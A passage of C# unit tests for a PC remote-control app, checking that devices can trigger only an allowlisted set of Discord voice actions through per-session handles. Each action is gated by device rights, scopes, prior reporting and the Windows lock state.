        // One place in the core and all parts (RemoteCommands*.cs) calls the host's "discord.action", and only after the
        // device's right, the data area, the report hook and the session lock are checked. Everything is reported before it
        // runs but the two reads (the lists of servers and channels), which change nothing on the PC: nothing else is silent.
        var files = Directory.GetFiles(Path.Combine(Repository.Root, "src", "EmberDeck", "Services", "Remote"), "RemoteCommands*.cs");
        Assert.True(files.Length >= 4, "core and parts not found");
        var calls = files.SelectMany(file => Regex.Matches(File.ReadAllText(file), @"Host\(\s*""discord\.action""").Select(_ => Path.GetFileName(file))).ToList();
        Assert.Equal(["RemoteCommands.Launch.cs"], calls);
        var part = Repository.Read("src/EmberDeck/Services/Remote/RemoteCommands.Launch.cs");
        var body = part[part.IndexOf("private async Task<JsonNode?> AskDiscord(Call c, JsonObject args, string? reported = null)", StringComparison.Ordinal)..];
        body = body[..body.IndexOf("\n    }", StringComparison.Ordinal)];
        var call = body.IndexOf("Host(\"discord.action\"", StringComparison.Ordinal);
        foreach (var check in new[] { "!c.Caller.Device.DiscordControl) throw RemoteRefused.NotGranted();", "Needs(c, RemoteScopes.DiscordVoice);",
                     "if (_hooks.DiscordAction is not { } report) throw RemoteRefused.PcOnly();", "if (_hooks.SessionLocked()) throw RemoteRefused.Locked();",
                     "if (!DiscordReads.Contains(action)) report(c.Caller, reported ?? action);" })
            Assert.InRange(body.IndexOf(check, StringComparison.Ordinal), 0, call);
        Assert.Contains("""DiscordReads = new[] { "servers", "channels" }.ToFrozenSet(""", part);
    }

    [Fact]
    public async Task DiscordActionListIsFixed()
    {
        // Only mute, sound, leaving, looking through servers and voice channels, joining, the favourites and a person's local
        // mute ("userMute", lane L9d): text channels, messages, the PC's own volumes, how loud a person is and anything else of
        // the host's "discord.action" stay on the PC.
        var host = new Host();
        var table = host.Table();
        foreach (var action in new[] { "textChannels", "messages", "watch", "inputVolume", "outputVolume", "userVolume", "usermute", "MUTE", "join ", "Servers", "guilds" })
            Assert.Equal(PcOnly, (await Refused(table, Discord, "discord.action", $$"""{"action":"{{action}}","id":"111","value":1}""")).Message);
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A("{}")));
        Assert.Empty(host.Calls);
        Assert.Empty(host.Reports);
    }

    [Fact]
    public async Task A_device_joins_a_favourite_of_the_pc_by_its_handle_only()
    {
        var host = new Host();
        var table = host.Table();
        // The favourites as the device gets them: a handle per channel, the channel's and the server's name.
        var favorites = (await table.RunAsync(Discord, "discord.action", A("""{"action":"favorites"}""")))!["channels"]!.AsArray();
        Assert.Equal(["Lounge|Demo-Server", "Spiele|Demo-Server"], favorites.Select(f => $"{f!["name"]}|{f["guildName"]}"));
        Assert.All(favorites, f => Assert.StartsWith("h", f!["id"]!.GetValue<string>()));
        Assert.DoesNotContain("111", Answer(favorites));
        Assert.DoesNotContain("900", Answer(favorites));
        Assert.Empty(host.Reports);
        // Joining sends the real channel id, after the report.
        await table.RunAsync(Discord, "discord.action", A($$"""{"action":"join","id":"{{favorites[1]!["id"]}}"}"""));
        Assert.Equal("""{"action":"join","id":"222"}""", Assert.Single(host.Calls).Args.ToJsonString(Json));
        Assert.Equal(["d1|discord|join"], host.Reports);
        // A real id, a handle of another kind or session, a channel that is no favourite: invalid, nothing runs.
        var other = new Caller(RemoteTier.Control, discordControl: true);
        var stray = other.Handles.Handle(RemoteHandles.DiscordChannel, "333");
        foreach (var id in new[] { "111", Discord.Handles.Handle(RemoteHandles.AudioDevice, "111"), Discord.Handles.Handle(RemoteHandles.DiscordChannel, "333"), stray })
            await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A($$"""{"action":"join","id":"{{id}}"}""")));
        Assert.Single(host.Calls);
        // Favourites need the right too.
        Assert.Equal(NotGranted, (await Refused(table, new Caller(RemoteTier.Launch), "discord.action", """{"action":"favorites"}""")).Message);
    }

    /// <summary>The PC in a call of the channel "777" (no favourite) with itself ("500") and two others.</summary>
    private const string InCall = """{"ready":true,"user":{"id":"500"},"voice":{"id":"777","name":"Lounge","voice_states":[{"user":{"id":"500"}},{"user":{"id":"501"}},{"user":{"id":"502"}}]}}""";

    [Fact]
    public async Task A_device_mutes_a_person_of_the_call_for_the_pc_only()
    {
        // Lane L9d: tapping another person on the phone mutes that person in the PC's Discord for the PC only (Discord's
        // local mute, SET_USER_VOICE_SETTINGS) – by the handle the device got for that person, only for someone in the
        // PC's call right now, never the PC's own user (that is "mute"), with true or false; it is reported first.
        var host = new Host();
        host.State["discord"] = JsonNode.Parse(InCall);
        var table = host.Table();
        var bea = Discord.Handles.Handle(RemoteHandles.DiscordUser, "502");
        Assert.Equal("true", Answer(await table.RunAsync(Discord, "discord.action", A($$"""{"action":"userMute","id":"{{bea}}","mute":true,"value":5}"""))));
        await table.RunAsync(Discord, "discord.action", A($$"""{"action":"userMute","id":"{{bea}}","mute":false}"""));
        Assert.Equal(["""{"action":"userMute","id":"502","mute":true}""", """{"action":"userMute","id":"502","mute":false}"""], host.Calls.Select(c => c.Args.ToJsonString(Json)));
        Assert.Equal(["d1|discord|userMute", "d1|discord|userMute"], host.Reports);
        // A real id, a handle of another kind or of another session, someone not in the call, the PC's own user; a mute
        // that is no true/false: invalid, nothing runs.
        var other = new Caller(RemoteTier.Control, discordControl: true);
        foreach (var id in new[] { "502", Discord.Handles.Handle(RemoteHandles.DiscordChannel, "502"), other.Handles.Handle(RemoteHandles.DiscordUser, "501"),
                     Discord.Handles.Handle(RemoteHandles.DiscordUser, "999"), Discord.Handles.Handle(RemoteHandles.DiscordUser, "500") })
            await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A($$"""{"action":"userMute","id":"{{id}}","mute":true}""")));
        foreach (var mute in new[] { "", ",\"mute\":\"true\"", ",\"mute\":1", ",\"mute\":null" })
            await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A($$"""{"action":"userMute","id":"{{bea}}"{{mute}}}""")));
        Assert.Equal(2, host.Calls.Count);
        // Outside a call nobody can be muted; without the right or the data area nothing at all.
        host.State["discord"] = JsonNode.Parse("""{"ready":true,"user":{"id":"500"}}""");
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A($$"""{"action":"userMute","id":"{{bea}}","mute":true}""")));
        host.State["discord"] = JsonNode.Parse(InCall);
        foreach (var caller in new[] { new Caller(RemoteTier.Control), new Caller(RemoteTier.View, discordControl: true),
                     new Caller(RemoteTier.Control, RemoteScopes.All & ~RemoteScopes.DiscordVoice, discordControl: true) })
            Assert.Equal(NotGranted, (await Refused(table, caller, "discord.action", $$"""{"action":"userMute","id":"{{caller.Handles.Handle(RemoteHandles.DiscordUser, "502")}}","mute":true}""")).Message);
        Assert.Equal(2, host.Calls.Count);
        // Never while Windows is locked.
        host.Locked = true;
        Assert.Equal(LockedText, (await Refused(table, Discord, "discord.action", $$"""{"action":"userMute","id":"{{bea}}","mute":true}""")).Message);
        Assert.Equal(2, host.Calls.Count);
    }

    [Fact]
    public async Task How_loud_a_person_is_no_device_sets_any_more()
    {
        // Muted or not is enough (0.37); what somebody has set in Discord stays there. Refused with every right, for somebody of the call too.
        var host = new Host();
        host.State["discord"] = JsonNode.Parse(InCall);
        var refused = await Refused(host.Table(), Discord, "discord.action", $$"""{"action":"userVolume","id":"{{Discord.Handles.Handle(RemoteHandles.DiscordUser, "502")}}","value":50}""");
        Assert.Equal(PcOnly, refused.Message);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Reports);
        // The window tells every display of a mute right after it, without keeping the tap waiting.
        Assert.Contains("""else if (Arg.OptStr(args, "action") == "userMute") PushDiscordAsync().Forget("discord-push");""", Repository.ReadMainWindow(), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_device_rejoins_the_call_it_just_left_for_a_minute()
    {
        // Lane L9d: "Gespräch verlassen – Wieder beitreten". The device that left may join that channel again (no
        // favourite) by the handle it had for it, from the same session, within a minute; anything else stays a favourite.
        var host = new Host();
        host.State["discord"] = JsonNode.Parse(InCall);
        var table = host.Table();
        var now = DateTimeOffset.UnixEpoch;
        table.Clock = () => now;
        var lounge = Discord.Handles.Handle(RemoteHandles.DiscordChannel, "777");
        // Not before leaving it.
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A($$"""{"action":"join","id":"{{lounge}}"}""")));
        await table.RunAsync(Discord, "discord.action", A("""{"action":"leave"}"""));
        host.State["discord"] = JsonNode.Parse("""{"ready":true,"user":{"id":"500"}}""");
        // Another session (its own handle for the same channel) may not.
        var other = new Caller(RemoteTier.Control, discordControl: true, session: "s2");
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(other, "discord.action", A($$"""{"action":"join","id":"{{other.Handles.Handle(RemoteHandles.DiscordChannel, "777")}}"}""")));
        now += TimeSpan.FromSeconds(50);
        await table.RunAsync(Discord, "discord.action", A($$"""{"action":"join","id":"{{lounge}}"}"""));
        Assert.Equal(["""{"action":"leave"}""", """{"action":"join","id":"777"}"""], host.Calls.Select(c => c.Args.ToJsonString(Json)));
        Assert.Equal(["d1|discord|leave", "d1|discord|join"], host.Reports);
        // Once only, and only within the minute.
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A($$"""{"action":"join","id":"{{lounge}}"}""")));
        host.State["discord"] = JsonNode.Parse(InCall);
        await table.RunAsync(Discord, "discord.action", A("""{"action":"leave"}"""));
        now += TimeSpan.FromSeconds(61);
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A($$"""{"action":"join","id":"{{lounge}}"}""")));
        Assert.Equal(3, host.Calls.Count);
    }

    [Fact]
    public async Task The_way_back_joins_when_the_pcs_state_still_shows_the_call_just_left()
    {
        // Final review nit: right after leaving, the PC's pushed state may still name the call just left. "Wieder
        // beitreten" then joins it (Discord's join of the channel it is in changes nothing) instead of "already in a call".
        var host = new Host();
        host.State["discord"] = JsonNode.Parse(InCall);
        var table = host.Table();
        var lounge = Discord.Handles.Handle(RemoteHandles.DiscordChannel, "777");
        await table.RunAsync(Discord, "discord.action", A("""{"action":"leave"}"""));
        Assert.Equal("true", Answer(await table.RunAsync(Discord, "discord.action", A($$"""{"action":"join","id":"{{lounge}}"}"""))));
        Assert.Equal(["""{"action":"leave"}""", """{"action":"join","id":"777"}"""], host.Calls.Select(c => c.Args.ToJsonString(Json)));
    }

    [Fact]
    public async Task The_way_back_opens_only_the_call_just_left_and_survives_the_lock()
    {
        // Fix round 1 of lane L9d. Within the minute the same session may join exactly the channel it left: another
        // channel that is no favourite stays refused (and spends the way back); a refusal by the lock or a missing hook
        // does not spend it; the way back never pulls the PC out of a call its user joined since; old entries go.
        var host = new Host();
        host.State["discord"] = JsonNode.Parse(InCall);
        var table = host.Table();
        var now = DateTimeOffset.UnixEpoch;
        table.Clock = () => now;
        var lounge = Discord.Handles.Handle(RemoteHandles.DiscordChannel, "777");
        var elsewhere = Discord.Handles.Handle(RemoteHandles.DiscordChannel, "888");
        string Join(string handle) => $$"""{"action":"join","id":"{{handle}}"}""";
        var left = """{"ready":true,"user":{"id":"500"}}""";

        // Another channel within the window: invalid, nothing runs, and the way back is spent.
        await table.RunAsync(Discord, "discord.action", A("""{"action":"leave"}"""));
        host.State["discord"] = JsonNode.Parse(left);
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A(Join(elsewhere))));
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Discord, "discord.action", A(Join(lounge))));
        Assert.Equal(["""{"action":"leave"}"""], host.Calls.Select(c => c.Args.ToJsonString(Json)));

        // Windows locked at the first try: "gesperrt"; unlocked within the minute: "Wieder beitreten" still works.
        host.State["discord"] = JsonNode.Parse(InCall);
        await table.RunAsync(Discord, "discord.action", A("""{"action":"leave"}"""));
        host.State["discord"] = JsonNode.Parse(left);
        host.Locked = true;
        Assert.Equal(LockedText, (await Refused(table, Discord, "discord.action", Join(lounge))).Message);
        host.Locked = false;
        now += TimeSpan.FromSeconds(20);
        await table.RunAsync(Discord, "discord.action", A(Join(lounge)));
        Assert.Equal("""{"action":"join","id":"777"}""", host.Calls[^1].Args.ToJsonString(Json));

        // The PC's user joined a call since: the way back refuses with a clear message and keeps the PC there.
        host.State["discord"] = JsonNode.Parse(InCall);
        await table.RunAsync(Discord, "discord.action", A("""{"action":"leave"}"""));
        host.State["discord"] = JsonNode.Parse("""{"ready":true,"user":{"id":"500"},"voice":{"id":"888","name":"Spiele","voice_states":[]}}""");
        var calls = host.Calls.Count;
        Assert.Equal("Der PC ist schon in einem Gespräch.", (await Refused(table, Discord, "discord.action", Join(lounge))).Message);
        Assert.Equal(calls, host.Calls.Count);

        // Entries of the past go when a session leaves (one per session, never growing without end).
        Assert.Equal(1, table.LeftCallsHeld);
        var second = new Caller(RemoteTier.Control, discordControl: true, session: "s2");
        host.State["discord"] = JsonNode.Parse(InCall);
        await table.RunAsync(second, "discord.action", A("""{"action":"leave"}"""));
        Assert.Equal(2, table.LeftCallsHeld);
        now += TimeSpan.FromSeconds(61);
        var third = new Caller(RemoteTier.Control, discordControl: true, session: "s3");
        await table.RunAsync(third, "discord.action", A("""{"action":"leave"}"""));
        Assert.Equal(1, table.LeftCallsHeld);
    }

    [Fact]
    public void A_device_start_never_counts_as_a_key_combination_confirmed_on_the_pc()
    {
        // The device's person tapped the tile; the PC's own tile still asks for its content (T2). How the runner keeps the
        // two apart: StepRunnerTests.A_device_start_never_asks_on_the_pc_and_never_counts_as_a_yes_there.
        Assert.Contains("RunStepsAsync(action, StepOrigin.Device, ", Repository.Read("src/EmberDeck/MainWindow.Steps.cs"));
    }
}
